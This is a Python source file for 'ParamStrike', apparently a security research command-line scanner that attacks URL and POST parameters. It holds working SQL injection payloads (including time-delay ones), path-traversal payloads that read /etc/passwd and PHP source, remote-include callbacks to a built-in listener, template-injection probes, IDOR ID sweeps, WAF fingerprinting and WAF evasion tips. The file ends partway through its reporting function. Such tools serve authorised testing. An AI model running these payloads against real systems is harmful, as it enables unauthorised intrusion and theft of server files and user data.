"""ParamStrike — evidence-backed LFI/RFI/SQLi parameter testing.

Philosophy: a vulnerability is only reported with a proof:
  SQLi  -> database error reflected, true/false differential, or measured delay
  LFI   -> real file content extracted from the target
  RFI   -> out-of-band callback received on the built-in listener
"""
from __future__ import annotations

import asyncio
import difflib
import http.server
import json
import re
import socket
import threading
import time
import urllib.parse
from dataclasses import dataclass, field
from typing import Annotated

import httpx
import typer
from rich.console import Console
from rich.panel import Panel
from rich.table import Table
from rich.text import Text

app = typer.Typer(help="Evidence-backed LFI, RFI and SQLi parameter testing.", no_args_is_help=True)
console = Console()

BANNER_LINES = [
    r"  ___                              _   _  __ _",
    r" | _ \__ _ _ _  __ _ _ __  ___ __| |_(_)/ _(_)_ _",
    " |  _/ _` | ' \\/ _` | '  \\/ -_|_</ / |  _| | ' \\",
    r" |_| \__,_|_||_\__, |_|_|_\___/__/_\_\_|_| |_|_||_|",
    r"               |___/",
]
BANNER_SUB = ['Evidence-backed param attacks', 'AraizCorp Security Research', 'Part of RedHarpoon (private) - https://github.com/araizcorp']
_BANNER_COLORS = ["bright_red", "red", "dark_orange", "gold1", "yellow"]


def _print_banner() -> None:
    for line, color in zip(BANNER_LINES, _BANNER_COLORS):
        console.print(Text(line, style=f"bold {color}"))
    console.print(Text("  " + BANNER_SUB[0], style="bold cyan"))
    console.print(Text("  " + BANNER_SUB[1], style="bold white"))
    console.print(Text("  " + BANNER_SUB[2], style="dim italic"))

SQL_ERRORS = [
    (r"SQL syntax.*MySQL", "MySQL"), (r"Warning.*mysql_", "MySQL"),
    (r"MySQLSyntaxErrorException", "MySQL"), (r"valid MySQL result", "MySQL"),
    (r"PgSqlException|PostgreSQL.*ERROR|psycopg2", "PostgreSQL"),
    (r"ORA-[0-9]{4,5}", "Oracle"), (r"Oracle error", "Oracle"),
    (r"Microsoft SQL Server|SqlException|System\.Data\.SqlClient", "MSSQL"),
    (r"SQLite3?::Exception|sqlite3?\.OperationalError|unrecognized token", "SQLite"),
    (r"Sybase message", "Sybase"), (r"DB2 SQL error", "DB2"),
]

SQL_ERROR_PAYLOADS = ["'", "\"", "')", "';-- ", "' OR '1'='1", "' AND extractvalue(1,concat(0x7e,version()))-- "]

# WAF identification: (name, evidence source, regex, confidence note)
WAF_SIGNATURES = [
    ("Cloudflare", "headers", r"cf-ray|cloudflare|__cf_bm|cf-chl", "CF-Ray header / challenge cookies"),
    ("AWS WAF / CloudFront", "headers", r"x-amz-(cf-id|requestid)|awselb/2\.0|x-amzn-requestid", "CloudFront / ALB headers"),
    ("Akamai Kona", "headers", r"akamai|x-akamai-", "Akamai headers"),
    ("Imperva Incapsula", "headers", r"incap_ses|visid_incap|x-iinfo|imperva", "Incapsula cookies/headers"),
    ("F5 BIG-IP ASM", "headers", r"bigip|f5_networks|x-wa-info|x-cnection", "BIG-IP cookies/headers"),
    ("Sucuri", "headers+body", r"sucuri|x-sucuri-id", "Sucuri headers/JS challenge"),
    ("ModSecurity (OWASP CRS)", "body", r"mod_security|modsecurity|not acceptable|owasp", "CRS block page fingerprint"),
    ("Microsoft Azure WAF", "headers+body", r"microsoft-azure-application-gateway|azurefd|x-msedge-ref", "Azure AppGW/Front Door headers"),
    ("Barracuda", "body+headers", r"barra_counter_session|barracuda", "Barracuda session cookie"),
    ("DenyALL / Rohde & Schwarz", "body", r"denyall|sessioncookie=", "DenyALL block page"),
    ("FortiWeb", "body+headers", r"fortiwaf|fortigate|fortiweb", "Fortinet WAF fingerprint"),
    ("Citrix NetScaler", "headers", r"ns_af|citrix_ns_id|netscaler", "NetScaler ADC cookies"),
    ("DDoS-Guard", "body+headers", r"ddos-guard|__ddg", "DDoS-Guard challenge"),
    ("Varnish (custom rules)", "headers", r"x-varnish|varnish", "Varnish cache layer with ACLs"),
]
WAF_PROBE_PAYLOAD = "' OR 1=1 UNION SELECT NULL,@@version-- <script>alert(1)</script>"
BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    (" AND 1=1", " AND 1=2"),
    ("' OR '1'='1'-- ", "' OR '1'='2'-- "),
]
TIME_PAYLOADS = [
    ("' AND SLEEP({t})-- ", ["MySQL", "MariaDB"]),
    (" AND (SELECT pg_sleep({t}))-- ", ["PostgreSQL"]),
    ("'; WAITFOR DELAY '0:0:{t}'-- ", ["MSSQL"]),
    ("' OR (SELECT 1 FROM (SELECT(SLEEP({t})))a)-- ", ["MySQL", "MariaDB"]),
]

LFI_PAYLOADS = [
    "../../../../../../etc/passwd", "../../../../etc/passwd", "/etc/passwd",
    "..\\..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "C:\\windows\\system32\\drivers\\etc\\hosts", "../../../../../../boot.ini",
    "php://filter/convert.base64-encode/resource=index",
    "php://filter/convert.base64-encode/resource=index.php",
]
LFI_PROOFS = [
    (r"root:.*:0:0:", "/etc/passwd (root entry)"),
    (r"\[boot loader\]", "boot.ini"),
    (r"# Copyright \(c\) 1993-2009 Microsoft Corp", "Windows hosts file"),
    (r"127\.0\.0\.1\s+localhost", "hosts file mapping"),
]


# SSTI: engine-agnostic math probes. A hit means the template engine EVALUATED
# our expression. Proof standard: TWO distinct expressions must both evaluate to
# their exact products as STANDALONE tokens — a random token like "PSEk49AySkt"
# (e.g. inside a Cloudflare challenge page) is NOT an evaluation.
SSTI_PROBES = [
    ("{{7*7}}", "49", "{{ }} (Jinja2/Twig/Nunjucks)"),
    ("${7*7}", "49", "${ } (FreeMarker/Velocity/Thymeleaf)"),
    ("<%= 7*7 %>", "49", "<%= %> (ERB)"),
    ("#{7*7}", "49", "#{ } (JSF/Spring)"),
    ("*{7*7}", "49", "*{ } (Pebble)"),
    ("{{11*11}}", "121", "{{ }} (Jinja2/Twig/Nunjucks)"),
    ("${11*11}", "121", "${ } (FreeMarker/Velocity/Thymeleaf)"),
]


def _standalone_number(body: str, number: str) -> int:
    """Index of `number` as a standalone token (not glued to alphanumerics), or -1."""
    for m in re.finditer(r"(?<![A-Za-z0-9_.])" + re.escape(number) + r"(?![A-Za-z0-9_.])", body):
        return m.start()
    return -1

@dataclass
class Finding:
    vuln: str
    parameter: str
    payload: str
    proof: str
    proof_type: str
    severity: str = "HIGH"
    extra: dict = field(default_factory=dict)


def _local_ip() -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("10.255.255.255", 1))
        return s.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        s.close()


class OobListener:
    """Embedded HTTP listener: any incoming request is RFI proof."""

    def __init__(self, port: int):
        self.port = port
        self.hits: list[str] = []
        self._server: http.server.ThreadingHTTPServer | None = None

    def start(self) -> None:
        listener = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):  # noqa: N802
                listener.hits.append(f"{self.client_address[0]} {self.path}")
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.end_headers()
                self.wfile.write(b"ParamStrike OOB canary")

            def log_message(self, *args):
                pass

        self._server = http.server.ThreadingHTTPServer(("0.0.0.0", self.port), Handler)
        threading.Thread(target=self._server.serve_forever, daemon=True).start()

    def stop(self) -> None:
        if self._server:
            self._server.shutdown()

    def wait_for_hit(self, timeout: float) -> str | None:
        deadline = time.time() + timeout
        while time.time() < deadline:
            if self.hits:
                return self.hits[0]
            time.sleep(0.2)
        return None


def _build_url(url: str, param: str, value: str) -> str:
    parsed = urllib.parse.urlsplit(url)
    pairs = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
    replaced = False
    out = []
    for k, v in pairs:
        if k == param:
            out.append((k, value)); replaced = True
        else:
            out.append((k, v))
    if not replaced:
        out.append((param, value))
    return urllib.parse.urlunsplit(parsed._replace(query=urllib.parse.urlencode(out)))


@dataclass
class RawRequest:
    """Parsed Burp-style raw HTTP request file (sqlmap -r equivalent)."""
    method: str
    url: str
    headers: dict
    body: dict | None          # parsed urlencoded form (POST)
    query_params: list[str]
    body_params: list[str]


def parse_burp_file(path: str, https: bool = False) -> RawRequest:
    text = open(path, encoding="utf-8", errors="replace").read()
    # Burp "Copy to file" uses CRLF; normalize before splitting (body may lack a
    # trailing blank line in GET captures)
    text = text.replace("\r\n", "\n").replace("\r", "\n")
    if "\n\n" in text:
        head, _, body_text = text.partition("\n\n")
    else:
        head, body_text = text, ""
    lines = head.split("\n")
    method, target, *_ = lines[0].split(" ")
    headers: dict[str, str] = {}
    for line in lines[1:]:
        if ":" in line:
            k, v = line.split(":", 1)
            headers[k.strip()] = v.strip()
    host = headers.pop("Host", "")
    headers.pop("Content-Length", None)
    scheme = "https" if https or headers.get("X-Forwarded-Proto") == "https" else "http"
    url = f"{scheme}://{host}{target}"
    parsed = urllib.parse.urlsplit(url)
    query_params = [k for k, _ in urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)]
    body: dict | None = None
    body_params: list[str] = []
    if method.upper() == "POST" and body_text.strip():
        body = dict(urllib.parse.parse_qsl(body_text.strip(), keep_blank_values=True))
        body_params = list(body.keys())
    return RawRequest(method.upper(), url, headers, body, query_params, body_params)


async def _fetch(client: httpx.AsyncClient, url: str, method: str, data: dict | None,
                 param: str, value: str, timeout: float,
                 headers: dict | None = None) -> tuple[httpx.Response, float]:
    if method == "POST" and data is not None:
        body = dict(data); body[param] = value
        t0 = time.perf_counter()
        resp = await client.request(method, url, data=body, headers=headers)
        return resp, time.perf_counter() - t0
    target = _build_url(url, param, value)
    t0 = time.perf_counter()
    resp = await client.request(method, target, headers=headers)
    return resp, time.perf_counter() - t0


def _similarity(a: str, b: str) -> float:
    return difflib.SequenceMatcher(None, a, b).ratio()


async def test_sqli(client, method, url, data, param, timeout, delay_threshold, headers=None) -> list[Finding]:
    findings = []
    baseline: tuple[str, int] | None = None

    for payload in SQL_ERROR_PAYLOADS:
        try:
            resp, _ = await _fetch(client, url, method, data, param, payload, timeout, headers=headers)
        except httpx.HTTPError:
            continue
        body = resp.text
        for pattern, engine in SQL_ERRORS:
            m = re.search(pattern, body, re.I | re.S)
            if m:
                snippet = body[max(0, m.start() - 60):m.end() + 60].replace("\n", " ")
                findings.append(Finding(
                    "SQLi (error-based)", param, payload,
                    f"[{engine}] {m.group(0)[:120]}", "database error",
                    extra={"engine": engine, "snippet": snippet},
                ))
                break
        if baseline is None and resp.status_code < 500:
            baseline = (body, resp.status_code)

    if baseline:
        for true_p, false_p in BOOLEAN_PAIRS:
            try:
                r_true, _ = await _fetch(client, url, method, data, param, true_p, timeout, headers=headers)
                r_false, _ = await _fetch(client, url, method, data, param, false_p, timeout, headers=headers)
            except httpx.HTTPError:
                continue
            if r_true.status_code == 500 or r_false.status_code == 500:
                continue
            sim = _similarity(r_true.text, r_false.text)
            len_ratio = min(len(r_true.text), len(r_false.text)) / max(len(r_true.text), len(r_false.text), 1)
            if sim < 0.85 and len_ratio < 0.9:
                findings.append(Finding(
                    "SQLi (boolean-based)", param, f"TRUE={true_p!r} FALSE={false_p!r}",
                    f"responses differ (similarity {sim:.0%}, length ratio {len_ratio:.0%})",
                    "differential",
                    extra={"true_len": len(r_true.text), "false_len": len(r_false.text)},
                ))
                break

    for template, engines in TIME_PAYLOADS:
        payload = template.format(t=int(delay_threshold))
        try:
            resp, elapsed = await _fetch(client, url, method, data, param, payload, timeout + delay_threshold + 3, headers=headers)
        except httpx.HTTPError:
            continue
        if elapsed >= delay_threshold * 0.9:
            findings.append(Finding(
                "SQLi (time-based)", param, payload,
                f"response delayed {elapsed:.1f}s (>= {delay_threshold}s)",
                "timing", extra={"engine_hint": "/".join(engines)},
            ))
            break
    return findings


async def test_lfi(client, method, url, data, param, timeout, headers=None) -> list[Finding]:
    findings = []
    seen_proofs: set[str] = set()
    for payload in LFI_PAYLOADS:
        try:
            resp, _ = await _fetch(client, url, method, data, param, payload, timeout, headers=headers)
        except httpx.HTTPError:
            continue
        body = resp.text
        for pattern, label in LFI_PROOFS:
            m = re.search(pattern, body, re.I)
            if m and label not in seen_proofs:
                snippet = body[max(0, m.start() - 40):m.end() + 80].replace("\n", " ")
                findings.append(Finding(
                    "LFI", param, payload,
                    f"{label}: {snippet[:160]}", "file content",
                ))
                seen_proofs.add(label)
                break
        if payload.startswith("php://filter") and re.fullmatch(r"[A-Za-z0-9+/=\s]+", body.strip()[:200]):
            import base64
            raw = body.strip()
            decoded = ""
            try:
                decoded = base64.b64decode(raw).decode("utf-8", errors="replace")
            except Exception:
                pass
            if decoded and "<?" not in decoded[:200]:  # require plausible PHP source
                continue
            snippet = decoded[:300] if decoded else raw[:120]
            findings.append(Finding(
                "LFI (php://filter)", param, payload,
                f"decoded source extracted ({len(decoded)} chars):\n{snippet}", "file content",
                extra={"decoded_chars": len(decoded)},
            ))
    return findings


async def test_ssti(client, method, url, data, param, timeout, headers=None) -> list[Finding]:
    """Template injection: report only if math probes were EVALUATED.

    Two distinct expressions must both appear as standalone tokens in the
    response (e.g. 49 and 121). Anything else (a '49' inside a random token,
    a Cloudflare challenge string...) is NOT proof.
    """
    findings = []
    try:
        base_resp, _ = await _fetch(client, url, method, data, param, "paramstrike7", timeout, headers=headers)
        baseline = base_resp.text
    except httpx.HTTPError:
        baseline = ""

    evaluated: list[tuple[str, str, str, str]] = []  # (payload, expected, syntax, snippet)
    for payload, expected, syntax in SSTI_PROBES:
        if any(expected == e for _, e, _, _ in evaluated):
            continue  # already proven this product with another syntax
        try:
            resp, _ = await _fetch(client, url, method, data, param, payload, timeout, headers=headers)
        except httpx.HTTPError:
            continue
        body = resp.text
        idx = _standalone_number(body, expected)
        if idx < 0:
            continue
        if _standalone_number(baseline, expected) >= 0:
            continue  # the number already sits in the baseline — not caused by us
        snippet = body[max(0, idx - 40):idx + 40].replace("\n", " ")
        evaluated.append((payload, expected, syntax, snippet))

    products = {e for _, e, _, _ in evaluated}
    if len(evaluated) >= 2 and len(products) >= 2:
        lines = [f"{p!r} -> {e} ({s})" for p, e, s, _ in evaluated[:3]]
        findings.append(Finding(
            "SSTI", param, ", ".join(p for p, _, _, _ in evaluated[:2]),
            "template evaluated: " + "; ".join(lines) + f" ...{evaluated[0][3]}...",
            "template evaluation",
            extra={"snippet": evaluated[0][3], "evaluations": lines},
        ))
    return findings


async def _raw_request(client: httpx.AsyncClient, method: str, url: str,
                     data: dict | None, headers: dict | None,
                     timeout: float) -> httpx.Response | None:
    try:
        return await client.request(method, url, data=data, headers=headers)
    except httpx.HTTPError:
        return None


async def test_idor(client, method, url, data, param, timeout,
                    headers_a: dict | None, headers_b: dict | None,
                    idor_range: tuple[int, int] | None = None) -> list[Finding]:
    """Broken access control: session B must read session A's resource.

    Proof standard: identical (status, length) between session A and session B is a
    confirmed read of another user's data; a range sweep reports exactly how many
    foreign IDs return 200 for session B.
    """
    findings = []

    async def fetch_as(headers: dict | None, value: str | None = None) -> httpx.Response | None:
        if value is not None:
            return (await _fetch(client, url, method, data, param, value, timeout, headers=headers))[0]
        return await _raw_request(client, method, url, data, headers, timeout)

    if idor_range is not None:
        lo, hi = idor_range
        total = hi - lo + 1
        baseline = await fetch_as(headers_b)  # B on the URL as-is
        hits: list[str] = []
        denied = 0
        for v in range(lo, hi + 1):
            resp = await fetch_as(headers_b, str(v))
            if resp is None:
                continue
            if resp.status_code != 200:
                denied += 1
                continue
            if baseline and resp.text == baseline.text:
                continue  # same object the URL already shows — not evidence of access to others
            hits.append(str(v))
        if hits:
            ratio = len(hits) / total
            two_sessions = headers_b is not None and headers_b != headers_a
            if ratio >= 0.9:
                # full-range readable: classic pattern for public-by-design
                # sequential content (e.g. /writeups?id=1..N). Not proof of a
                # broken control by itself — the authorization model decides.
                findings.append(Finding(
                    "IDOR? (sequential public enumeration)", param, f"{param}={lo}..{hi}",
                    f"{len(hits)}/{total} IDs ({ratio:.0%}) return 200 with distinct content. "
                    f"Pattern matches PUBLIC-BY-DESIGN content (writeups, products, posts). "
                    f"Verify whether these objects should require authentication. If they are "
                    f"meant to be private, this is a full broken-access-control; if public, "
                    f"it is not a finding.",
                    "authorization model check required",
                    severity="MEDIUM",
                    extra={"hits": hits[:20], "range": [lo, hi], "coverage": ratio},
                ))
            elif two_sessions:
                findings.append(Finding(
                    "IDOR (range sweep)", param, f"{param}={lo}..{hi}",
                    f"session B retrieved {len(hits)} object(s) with foreign IDs "
                    f"({denied} requests were denied — inconsistent access control): "
                    f"{', '.join(hits[:10])}{'...' if len(hits) > 10 else ''}",
                    "access control bypass",
                    extra={"hits": hits, "range": [lo, hi], "denied": denied},
                ))
            elif denied > 0:
                # Mixed 200/403 for an anonymous session: the app DOES enforce
                # access control (it sent 403s) but skipped it on these objects.
                # That inconsistency is hard evidence of broken access control.
                findings.append(Finding(
                    "IDOR (inconsistent access control)", param, f"{param}={lo}..{hi}",
                    f"the app enforces auth on some IDs ({denied} requests returned 4xx) "
                    f"but served {len(hits)} foreign objects to an ANONYMOUS session without "
                    f"any check: {', '.join(hits[:10])}{'...' if len(hits) > 10 else ''}. "
                    f"Because sibling IDs were denied, these are not public-by-design: "
                    f"the authorization check is missing on specific objects.",
                    "access control bypass (inconsistent enforcement)",
                    extra={"hits": hits, "range": [lo, hi], "denied": denied},
                ))
            else:
                findings.append(Finding(
                    "IDOR? (range sweep — unauthenticated)", param, f"{param}={lo}..{hi}",
                    f"anonymous session retrieved {len(hits)}/{total} objects with foreign IDs "
                    f"and none were denied. If this content must be private, it is a finding; "
                    f"if it is public, it is not. Provide --low-priv with a second session "
                    f"to prove cross-user access.",
                    "authorization model check required",
                    severity="MEDIUM",
                    extra={"hits": hits[:20], "range": [lo, hi], "coverage": ratio},
                ))
        return findings

    resp_a = await fetch_as(headers_a)
    resp_b = await fetch_as(headers_b)
    if resp_a is None or resp_b is None:
        return findings
    if resp_b.status_code != 200:
        return findings  # B cannot even reach it — no bypass to report
    if resp_a.status_code == 200 and resp_a.text == resp_b.text:
        snippet = resp_b.text[:200].replace("\n", " ")
        two_sessions = headers_b is not None and headers_b != headers_a
        if two_sessions:
            findings.append(Finding(
                "IDOR", param, "(same request, two sessions)",
                f"session B (low-priv) received the SAME {len(resp_b.content)}-byte object as "
                f"session A (status {resp_b.status_code}): {snippet}...",
                "access control bypass",
                extra={"size_b": len(resp_b.content)},
            ))
        else:
            findings.append(Finding(
                "IDOR? (unauthenticated read)", param, "(same request, anonymous)",
                f"anonymous session received the {len(resp_b.content)}-byte object "
                f"(status {resp_b.status_code}): {snippet}...\n"
                "This only proves the resource does NOT require auth. If it should "
                "(user profile, invoice, dashboard), it is broken access control; "
                "if it is public content, it is not a finding.",
                "authorization model check required",
                severity="MEDIUM",
                extra={"size_b": len(resp_b.content)},
            ))
    return findings


async def test_rfi(client, method, url, data, param, timeout, oob: OobListener | None,
                   public_host: str | None, headers=None) -> list[Finding]:
    if oob is None:
        return []
    findings = []
    canary = f"paramstrike_{int(time.time())}"
    oob_url = f"http://{public_host or _local_ip()}:{oob.port}/{canary}"
    payloads = [oob_url, f"{oob_url}#", f"{oob_url}?", f"//{oob_url.split('://')[1]}"]
    for payload in payloads:
        before = len(oob.hits)
        try:
            await _fetch(client, url, method, data, param, payload, timeout, headers=headers)
        except httpx.HTTPError:
            pass
        hit = oob.wait_for_hit(timeout=8)
        if hit and len(oob.hits) > before:
            findings.append(Finding(
                "RFI", param, payload,
                f"target fetched {hit} from our listener (out-of-band hit)",
                "OOB callback",
            ))
            break
    return findings


@app.callback(invoke_without_command=True)
def _main(ctx: typer.Context) -> None:
    """Evidence-backed LFI, RFI and SQLi parameter testing."""
    _print_banner()
    if ctx.invoked_subcommand is None:
        console.print(ctx.get_help())


@app.command()
def scan(
    url: Annotated[str | None, typer.Argument(help="Target URL containing the parameter (e.g. http://t/page.php?id=1)")] = None,
    request_file: Annotated[str | None, typer.Option("--request", "-r", help="Burp-style raw request file (sqlmap -r equivalent)")] = None,
    https: Annotated[bool, typer.Option("--https", help="Force https scheme when using -r (default: http)")] = False,
    param: Annotated[str | None, typer.Option("--param", "-p", help="Parameter to test (default: every parameter found)")] = None,
    data: Annotated[str | None, typer.Option("--data", "-d", help="POST body, e.g. 'user=1&pass=2' (switches to POST)")] = None,
    classes: Annotated[str, typer.Option("--classes", "-c", help="Comma list: sqli,lfi,rfi,ssti,idor (default: all)")] = "sqli,lfi,rfi,ssti,idor",
    low_priv: Annotated[str | None, typer.Option("--low-priv", help="Session B for IDOR: 'Cookie: session=...' or 'Name: value' (repeated via comma)")] = None,
    idor_range: Annotated[str | None, typer.Option("--idor-range", help="Range sweep for IDOR, e.g. '190-210' (needs --param)")] = None,
    timeout: Annotated[float, typer.Option("--timeout")] = 10.0,
    delay: Annotated[int, typer.Option("--delay", help="Seconds expected for time-based SQLi")] = 5,
    oob_port: Annotated[int, typer.Option("--oob-port", help="Port for the embedded RFI callback listener")] = 8888,
    public_host: Annotated[str | None, typer.Option("--public-host", help="Our reachable IP/host for RFI callbacks")] = None,
    proxy: Annotated[str | None, typer.Option("--proxy", help="e.g. http://127.0.0.1:8080")] = None,
    json_output: Annotated[str | None, typer.Option("--json")] = None,
) -> None:
    """Test a URL parameter for LFI, RFI and SQLi — only with proof.

    Supply the URL directly, or a Burp request file with -r (method, path, headers,
    cookies and body are preserved — including your authenticated session).
    """
    headers: dict | None = None
    raw: RawRequest | None = None
    if request_file:
        raw = parse_burp_file(request_file, https=https)
        url = raw.url
        method = raw.method
        body = raw.body
        headers = raw.headers
        found = raw.query_params + raw.body_params
        console.print(f"[dim]Loaded request: {method} {url} · headers: {len(headers)}[/dim]")
    else:
        if not url:
            console.print("[red]Provide a URL or use --request/-r with a Burp request file.[/red]")
            raise typer.Exit(1)
        method = "POST" if data else "GET"
        body = dict(urllib.parse.parse_qsl(data)) if data else None
        parsed = urllib.parse.urlsplit(url)
        found = [k for k, _ in urllib.parse.parse_qsl(parsed.query)]

    params = [param.strip("\\")] if param else [p.strip("\\") for p in found]
    if not params:
        console.print("[red]No parameter found to test. Use --param, a URL with query string, or a -r request with parameters.[/red]")
        raise typer.Exit(1)

    enabled = {c.strip().lower() for c in classes.split(",")}
    proxy_arg = proxy if proxy else None

    # --- IDOR setup: session B context ---
    headers_b: dict | None = None
    idor_rng: tuple[int, int] | None = None
    idor_params: list[str] = []
    if "idor" in enabled:
        if low_priv:
            headers_b = {}
            for h in low_priv.split(","):
                if ":" in h:
                    k, v = h.split(":", 1)
                    headers_b[k.strip()] = v.strip()
        elif headers:
            # default session B: strip auth material (anonymous request)
            headers_b = {k: v for k, v in headers.items()
                         if k.lower() not in ("cookie", "authorization", "x-api-key")}
            console.print("[dim]IDOR: no --low-priv given, session B = same request without "
                          "Cookie/Authorization (anonymous).[/dim]")
        else:
            headers_b = None  # fully anonymous URL
        if idor_range:
            try:
                lo_s, hi_s = idor_range.split("-", 1)
                idor_rng = (int(lo_s), int(hi_s))
                if not param:
                    console.print("[red]--idor-range needs --param to know which ID to sweep.[/red]")
                    raise typer.Exit(1)
                idor_params = [param]
            except ValueError:
                console.print("[red]--idor-range must look like '190-210'.[/red]")
                raise typer.Exit(1)
        else:
            idor_params = params

    # --- WAF pre-check: always run before testing ---
    waf_hits: list[tuple[str, str, str]] = []
    waf_blocked = False
    parsed0 = urllib.parse.urlsplit(url)
    sep0 = "&" if parsed0.query else "?"
    probe_url0 = f"{url}{sep0}x={urllib.parse.quote(WAF_PROBE_PAYLOAD)}"

    async def waf_preflight() -> None:
        nonlocal waf_hits, waf_blocked
        limits = httpx.Limits(max_connections=3)
        async with httpx.AsyncClient(verify=False, follow_redirects=False,
                                   proxy=proxy_arg, limits=limits) as client:
            try:
                base = await client.get(url, headers=headers)
            except httpx.HTTPError:
                return
            try:
                probe = await client.get(probe_url0, headers=headers)
            except httpx.HTTPError:
                return
            waf_hits = _detect_waf(probe, base)
            waf_blocked = probe.status_code in (403, 406, 419, 429, 501) or (
                probe.status_code != base.status_code
                and len(probe.content) < len(base.content) * 0.7)

    asyncio.run(waf_preflight())
    if waf_hits:
        names = ", ".join(n for n, _, _ in waf_hits)
        console.print(Panel(
            f"[bold red]WAF detected: {names}[/bold red]\n"
            "Evidence: " + "; ".join(f"{n} ({w})" for n, w, _ in waf_hits) + "\n"
            "[yellow]Payloads are likely being filtered — negative results are NOT trustworthy.[/yellow]\n"
            "[dim]Strategies: encoding (URL-double, unicode), parameter pollution, HTTP verb tampering,[/dim]\n"
            "[dim]or target a non-WAF path (static asset dirs, API endpoints, internal ports).[/dim]",
            title="WAF PRE-CHECK", border_style="yellow",
        ))
    elif waf_blocked:
        console.print(Panel(
            "[yellow]Probe was blocked (WAF-like heuristic) but no known fingerprint matched.[/yellow]\n"
            "[dim]Likely custom/generic WAF or rate limiting. Negative results may be unreliable.[/dim]",
            title="WAF PRE-CHECK", border_style="yellow",
        ))
    else:
        console.print("[dim]WAF pre-check: no WAF detected — scan results can be trusted.[/dim]")

    async def run() -> list[Finding]:
        findings: list[Finding] = []
        limits = httpx.Limits(max_connections=10)
        async with httpx.AsyncClient(verify=False, follow_redirects=False,
                                     proxy=proxy_arg, limits=limits) as client:
            for target_param in params:
                from rich.markup import escape
                console.print(f"[cyan]·[/cyan] Testing parameter [bold]{escape(target_param)}[/bold] "
                              f"({method}) classes: [dim]{escape(str(sorted(enabled)))}[/dim]")
                if "sqli" in enabled:
                    findings += await test_sqli(client, method, url, body, target_param,
                                                timeout, delay, headers=headers)
                if "lfi" in enabled:
                    findings += await test_lfi(client, method, url, body, target_param,
                                             timeout, headers=headers)
                if "ssti" in enabled:
                    findings += await test_ssti(client, method, url, body, target_param,
                                              timeout, headers=headers)
                if "idor" in enabled:
                    for hp in idor_params:
                        findings += await test_idor(client, method, url, body, hp,
                                                      timeout, headers, headers_b, idor_rng)
        return findings

    oob = None
    if "rfi" in enabled:
        oob = OobListener(oob_port)
        oob.start()
        console.print(f"[green][+] OOB listener on 0.0.0.0:{oob_port} "
                      f"(advertise http://{public_host or _local_ip()}:{oob_port}/)[/green]")

    loop_findings = asyncio.run(run())

    if "rfi" in enabled and oob is not None:
        async def rfi_run() -> list[Finding]:
            limits = httpx.Limits(max_connections=5)
            async with httpx.AsyncClient(verify=False, follow_redirects=False,
                                         proxy=proxy_arg, limits=limits) as client:
                out: list[Finding] = []
                for target_param in params:
                    out += await test_rfi(client, method, url, body, target_param, timeout,
                                          oob, public_host, headers=headers)
                return out
        loop_findings += asyncio.run(rfi_run())
        oob.stop()

    if not loop_findings and (waf_hits or waf_blocked):
        which = ", ".join(n for n, _, _ in waf_hits) if waf_hits else "unknown/generic WAF"
        console.print(f"[yellow]No findings — but a WAF was detected ({which}).[/yellow]")
        console.print("[yellow]This is a FILTERED negative: the WAF may have blocked the payloads. "
                      "Do not report 'not vulnerable' based on this scan.[/yellow]")

    _report(loop_findings, url, method, params, json_output)


def _detect_waf(resp: httpx.Response, baseline: httpx.Response | None) -> list[tuple[str, str, str]]:
    """Return [(name, evidence, note)] for every WAF signature that matches."""
    hay_headers = "\n".join(f"{k}: {v}" for k, v in resp.headers.items()).lower()
    hay_body = resp.text.lower()
    hits = []
    for name, source, pattern, note in WAF_SIGNATURES:
        src = source.replace("+body", "")
        matched = False
        where = ""
        if "headers" in source and re.search(pattern, hay_headers, re.I):
            matched, where = True, "response headers"
        if not matched and "body" in source and re.search(pattern, hay_body, re.I):
            matched, where = True, "response body"
        if matched:
            hits.append((name, where, note))
    return hits


@app.command()
def waf(
    url: Annotated[str, typer.Argument(help="Target URL (a normal page of the app)")],
    timeout: Annotated[float, typer.Option("--timeout")] = 10.0,
    proxy: Annotated[str | None, typer.Option("--proxy", help="e.g. http://127.0.0.1:8080")] = None,
) -> None:
    """Detect the WAF in front of the target — passive headers + active probe.

    Sends one offensive probe and compares the response against a clean baseline.
    Reports which WAF fired, on what evidence, and whether the block looks
    generic (status-only) or branded (fingerprinted).
    """
    parsed = urllib.parse.urlsplit(url)
    sep = "&" if parsed.query else "?"
    probe_url = f"{url}{sep}x={urllib.parse.quote(WAF_PROBE_PAYLOAD)}"

    async def run():
        limits = httpx.Limits(max_connections=5)
        async with httpx.AsyncClient(verify=False, follow_redirects=False,
                                     proxy=proxy if proxy else None, limits=limits) as client:
            try:
                baseline = await client.get(url)
            except httpx.HTTPError as e:
                console.print(f"[red]Baseline request failed: {e}[/red]")
                raise typer.Exit(1)
            try:
                probe = await client.get(probe_url)
            except httpx.HTTPError as e:
                console.print(f"[red]Probe request failed: {e}[/red]")
                raise typer.Exit(1)
            return baseline, probe

    baseline, probe = asyncio.run(run())

    hits = _detect_waf(probe, baseline)
    blocked = probe.status_code in (403, 406, 419, 429, 501) or (
        probe.status_code != baseline.status_code
        and len(probe.content) < len(baseline.content) * 0.7
    )

    console.print(f"[dim]Baseline: {baseline.status_code} ({len(baseline.content)} B) · "
                  f"Probe: {probe.status_code} ({len(probe.content)} B)[/dim]")

    if hits:
        table = Table("WAF", "Evidence in", "Fingerprint")
        for name, where, note in hits:
            table.add_row(f"[bold red]{name}[/bold red]", where, note)
        console.print("\n[bold]WAF detected[/bold]")
        console.print(table)
        console.print(f"[yellow]Impact: SQLi/LFI payloads on this target are likely filtered "
                      f"— negative scan results are NOT trustworthy.[/yellow]")
    elif blocked:
        console.print("\n[yellow]WAF-like behavior detected (block heuristic), but no known "
                      "fingerprint matched.[/yellow]")
        console.print(f"[dim]Probe returned {probe.status_code} with {len(probe.content)} B "
                      f"vs baseline {len(baseline.content)} B — likely a custom/generic WAF or rate limiting.[/dim]")
    else:
        console.print("\n[green]No WAF signature matched and probe was not blocked.[/green]")
        console.print("[dim]No known WAF in front of this target (or it is transparent to this probe).[/dim]")


def _report(findings: list[Finding], url: str, method: str, params: list[str],
            json_output: str | None) -> None:
    if not findings:
        console.print("\n[green]No LFI/RFI/SQLi could be proven on the supplied parameter(s).[/green]")
